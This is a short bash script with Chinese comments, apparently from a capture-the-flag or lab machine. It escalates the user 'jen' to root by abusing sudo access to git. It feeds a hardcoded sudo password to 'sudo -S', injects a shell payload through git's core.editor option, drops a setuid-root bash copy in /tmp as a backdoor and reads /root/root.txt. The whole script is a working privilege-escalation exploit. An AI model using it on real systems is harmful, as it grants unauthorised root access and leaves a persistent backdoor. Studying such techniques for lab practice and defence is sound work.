#!/bin/bash
# jen -> root：sudo git（GTFOBins）。
#
# jen 可執行 sudo /usr/bin/git。互動式的標準路徑是
#     sudo git -p help config   ->   !/bin/sh
# 這裡改成非互動式：濫用 core.editor（git config -e 會以 root 啟動它），
# 放一支 setuid-root 的 bash，並讀取 /root/root.txt。
#
# 以 jen 身分在靶機上執行。
PW="binzpbeocnexoe"
PAY='cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash; cat /root/root.txt > /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt'

echo "$PW" | sudo -S git -c "core.editor=sh -c '$PAY' #" config -e --global 2>/dev/null

/tmp/rootbash -p -c 'id; cat /root/root.txt'
